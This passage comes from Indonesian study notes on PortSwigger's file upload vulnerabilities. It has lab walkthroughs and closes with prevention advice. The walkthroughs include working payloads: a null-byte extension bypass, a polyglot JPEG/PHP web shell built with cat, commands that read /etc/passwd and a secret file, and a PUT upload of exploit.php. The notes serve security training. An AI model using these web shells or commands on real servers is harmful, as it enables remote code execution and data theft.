   Upload berhasil, tetapi Apache menyajikannya sebagai gambar (tidak dieksekusi).
4. Gunakan null byte untuk memotong nama file tersimpan kembali ke `.php`:
   ```text
   filename="collect-secret.php%00.jpg"
   ```
5. Request `GET /files/avatars/collect-secret.php` — file berjalan sebagai PHP.
6. Respons mengembalikan secret — submit di banner lab — **lab solved**.

##### Referensi

<details>
<summary>5. Web Shell Upload via Obfuscated File Extension — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=GnUfp6z_Vu4
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. Certain file extensions are blacklisted in this lab, but this defense can be bypassed using a classic obfuscation technique. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Validasi isi file yang cacat

Alih-alih mempercayai `Content-Type` yang dispesifikasikan dalam request secara implisit, server yang lebih aman mencoba memverifikasi bahwa isi file benar-benar cocok dengan yang diharapkan.

Dalam kasus fungsi upload gambar, server mungkin mencoba memverifikasi properti intrinsik tertentu dari gambar, seperti dimensinya. Jika kamu mencoba mengunggah skrip PHP, misalnya, ia sama sekali tidak punya dimensi. Oleh karena itu, server bisa menyimpulkan bahwa itu tidak mungkin gambar, dan menolak upload-nya.

## Validasi isi file yang cacat - Lanjutan

Demikian pula, tipe file tertentu mungkin selalu berisi sequence byte spesifik di header atau footer-nya. Ini bisa dipakai seperti fingerprint atau signature untuk menentukan apakah isinya cocok dengan tipe yang diharapkan. Sebagai contoh, file JPEG selalu dimulai dengan byte `FF D8 FF`.

Ini adalah cara yang jauh lebih kuat untuk memvalidasi tipe file, tetapi bahkan ini tidak kebal. Menggunakan alat khusus, seperti ExifTool, bisa jadi sepele untuk membuat file polyglot JPEG berisi kode berbahaya dalam metadata-nya.

### Lab: Remote code execution via polyglot web shell upload

Lab ini berisi fungsi upload gambar yang rentan. Meskipun ia memeriksa isi file untuk memverifikasi bahwa itu gambar asli, masih memungkinkan untuk mengunggah dan mengeksekusi kode server-side.

<details>
<summary>Detail lab, screenshot & walkthrough 0.6</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar, lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab. Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`.

**Screenshots:**

![Halaman login — lab: polyglot web shell (belum selesai)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/02-my-account.png)

![Folder payload — collect-secret.php](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/03-payload-folder.png)

![Lab belum selesai](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/04-lab-not-solved.png)

![Upload ditolak — 'Error: file is not a valid image'](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/05-upload-phpjpg-error.png)

![Burp HTTP history — request upload](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/06-http-history.png)

![Repeater — POST /my-account/avatar (rce.php)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/07-repeater-post-rce.png)

![Riset — polyglot JPEG + PHP (header gambar valid + kode)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/08-polyglot-research.png)

![File manager — file polyglot rce.jpg](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/09-file-manager-rce-jpg.png)

![My Account — sebelum upload](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/10-my-account-2.png)

![Upload rce.jpg — JPEG valid, lolos cek isi](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/11-upload-rce-jpg.png)

![Repeater — POST rce.jpg (200)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/12-post-rce-jpg.png)

![Upload rce.php sebagai image/jpeg — polyglot diterima (200)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/13-upload-rce-php-polyglot.png)

![Repeater — GET /files/avatars/rce.php mengeksekusi polyglot](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/14-get-rce-php.png)

![RCE — /files/avatars/rce.php?command=id](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/15-command-id.png)

![RCE — ?command=cat /etc/passwd](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/16-command-passwd.png)

![Repeater — GET rce.php (eksekusi command)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/17-get-rce.png)

![RCE — ?command=cat /home/carlos/secret membocorkan secret](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/18-command-secret.png)

![RCE — ?command=cat /home/carlos/secret | uniq](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/19-command-secret-uniq.png)

![My Account — refresh](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/20-my-account-3.png)

![Lab selesai — polyglot web shell RCE](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/21-lab-solved.png)

##### Tutorial

1. Login dengan `wiener:peter` dan buka **My account**.
2. Coba unggah `collect-secret.php.jpg` biasa — ditolak (`Error: file is not a valid image`).
3. Buat file **polyglot** `rce.php` yang valid sebagai JPEG dengan PHP ditambahkan — tanpa ExifTool, cukup tempel JPEG asli dengan kodenya:
   ```bash
   cat any-valid.jpg shell.php > rce.php
   ```
   `shell.php` berisi:
   ```php
   <?php echo system($_GET['command']); ?>
   ```
   File tetap punya header JPEG (lolos cek gambar) dan tetap berakhir dengan PHP.
4. Upload `rce.php` dengan `Content-Type: image/jpeg` — cek isi melihat gambar valid dan menerimanya.
5. Request `GET /files/avatars/rce.php` — PHP mengeksekusi.
6. Jalankan command via parameter `command`:
   ```text
   /files/avatars/rce.php?command=id
   /files/avatars/rce.php?command=cat /etc/passwd
   /files/avatars/rce.php?command=cat /home/carlos/secret
   ```
7. Respons mengembalikan secret — submit di banner lab — **lab solved**.

##### Referensi

<details>
<summary>6. Web Shell via Polyglot File Upload! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=uGk5_yDbSeQ
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn how we can insert code into the metadata of a file. We are also going to look at how we can create polyglot files leading to sanitization routine bypasses.  

</details>

</details>

## Eksploitasi race condition pada file upload

Framework modern lebih tangguh terhadap serangan semacam ini. Mereka umumnya tidak mengunggah file langsung ke tujuan akhirnya di filesystem. Sebaliknya, mereka mengambil tindakan pencegahan seperti mengunggah ke direktori sementara yang ter-sandbox dulu dan merandomisasi nama untuk menghindari menimpa file yang ada. Mereka kemudian melakukan validasi pada file sementara ini dan baru mentransfernya ke tujuan setelah dianggap aman.

Meski begitu, developer kadang mengimplementasikan pemrosesan upload file mereka sendiri secara independen dari framework apa pun. Ini tidak hanya cukup rumit untuk dilakukan dengan baik, tetapi juga bisa memperkenalkan race condition berbahaya yang memungkinkan penyerang sepenuhnya melewati bahkan validasi paling kuat.

## Eksploitasi race condition pada file upload - Lanjutan

Sebagai contoh, beberapa website mengunggah file langsung ke filesystem utama lalu menghapusnya lagi jika tidak lolos validasi. Perilaku semacam ini tipikal pada website yang mengandalkan software antivirus dan sejenisnya untuk memeriksa malware. Ini mungkin hanya memakan beberapa milidetik, tetapi selama waktu singkat file itu ada di server, penyerang berpotensi masih bisa mengeksekusinya.

Kerentanan ini sering kali sangat halus, membuatnya sulit dideteksi selama blackbox testing kecuali kamu bisa menemukan cara membocorkan source code yang relevan.

### Race condition pada upload file berbasis URL

Race condition serupa bisa terjadi pada fungsi yang memungkinkanmu mengunggah file dengan memberikan URL. Dalam kasus ini, server harus mengambil file lewat internet dan membuat salinan lokal sebelum bisa melakukan validasi apa pun.

Karena file dimuat menggunakan HTTP, developer tidak bisa memakai mekanisme bawaan framework mereka untuk memvalidasi file secara aman. Sebaliknya, mereka mungkin membuat proses sendiri secara manual untuk menyimpan sementara dan memvalidasi file, yang mungkin tidak cukup aman.

### Race condition pada upload file berbasis URL - Lanjutan

Sebagai contoh, jika file dimuat ke direktori sementara dengan nama yang dirandomisasi, secara teori seharusnya mustahil bagi penyerang untuk mengeksploitasi race condition apa pun. Jika mereka tidak tahu nama direktorinya, mereka tidak akan bisa me-request file untuk memicu eksekusinya. Di sisi lain, jika nama direktori yang dirandomisasi dihasilkan menggunakan fungsi pseudo-random seperti `uniqid()` milik PHP, ia berpotensi bisa di-brute-force.

Untuk mempermudah serangan semacam ini, kamu bisa mencoba memperpanjang waktu yang dibutuhkan untuk memproses file, sehingga memperpanjang jendela untuk brute-force nama direktori. Salah satu caranya adalah dengan mengunggah file yang lebih besar. Jika diproses dalam potongan, kamu berpotensi memanfaatkan ini dengan membuat file berbahaya dengan payload di awal, diikuti sejumlah besar byte padding sembarang.

## Eksploitasi file upload tanpa remote code execution

Dalam contoh yang telah kita lihat sejauh ini, kita bisa mengunggah skrip server-side untuk remote code execution. Ini adalah konsekuensi paling serius dari fungsi upload file yang tidak aman, tetapi kerentanan ini masih bisa dieksploitasi dengan cara lain.

### Mengunggah skrip client-side berbahaya

Meskipun kamu mungkin tidak bisa mengeksekusi skrip di server, kamu mungkin masih bisa mengunggah skrip untuk serangan client-side. Sebagai contoh, jika kamu bisa mengunggah file HTML atau gambar SVG, kamu berpotensi memakai tag `<script>` untuk membuat payload XSS tersimpan.

Jika file yang diunggah kemudian muncul di halaman yang dikunjungi pengguna lain, browser mereka akan mengeksekusi skrip saat mencoba merender halaman. Perlu dicatat bahwa karena pembatasan same-origin policy, serangan semacam ini hanya akan bekerja jika file yang diunggah disajikan dari origin yang sama dengan tempat kamu mengunggahnya.

### Eksploitasi kerentanan pada parsing file yang diunggah

Jika file yang diunggah tampaknya tersimpan dan disajikan server dengan aman, pilihan terakhir adalah mencoba mengeksploitasi kerentanan spesifik pada parsing atau pemrosesan format file berbeda. Sebagai contoh, jika kamu tahu server mem-parsing file berbasis XML, seperti file Microsoft Office `.doc` atau `.xls`, ini berpotensi menjadi vektor serangan XXE injection.

## Mengunggah file menggunakan PUT

Perlu dicatat bahwa beberapa web server mungkin dikonfigurasi untuk mendukung `PUT` request. Jika pertahanan yang sesuai tidak ada, ini bisa menyediakan cara alternatif untuk mengunggah file berbahaya, bahkan ketika fungsi upload tidak tersedia via antarmuka web.

```
PUT /images/exploit.php HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-httpd-php
Content-Length: 49

<?php echo file_get_contents('/path/to/file');?>
```

>Tip: kamu bisa mencoba mengirim request `OPTIONS` ke endpoint berbeda untuk menguji mana pun yang mengiklankan dukungan metode `PUT`.

## Cara mencegah file upload vulnerabilities

Mengizinkan pengguna mengunggah file adalah hal yang umum dan tidak harus berbahaya selama kamu mengambil tindakan pencegahan yang tepat. Secara umum, cara paling efektif untuk melindungi website milikmu sendiri dari kerentanan ini adalah menerapkan semua praktik berikut:

- Periksa ekstensi file terhadap whitelist ekstensi yang diizinkan, bukan blacklist yang dilarang. Jauh lebih mudah menebak ekstensi mana yang mungkin ingin kamu izinkan daripada menebak ekstensi mana yang mungkin dicoba diunggah penyerang.
- Pastikan nama file tidak berisi substring apa pun yang mungkin diinterpretasikan sebagai direktori atau sequence traversal (`../`).
- Ganti nama file yang diunggah untuk menghindari tabrakan yang bisa menyebabkan file yang ada ditimpa.
- Sebisa mungkin, gunakan framework mapan untuk preprocessing upload file daripada mencoba menulis mekanisme validasi sendiri.

## Selamat! Kamu telah menyelesaikan File Upload.

**File Upload**

Learning path ini mencakup file upload vulnerabilities — dari upload tanpa pembatasan & validasi cacat sampai webshell RCE, path traversal, bypass blacklist, polyglot, dan race condition — plus cara mencegahnya.

[PortSwigger – File Upload Learning Path](https://portswigger.net/web-security/file-upload)

**Status:** Selesai ✓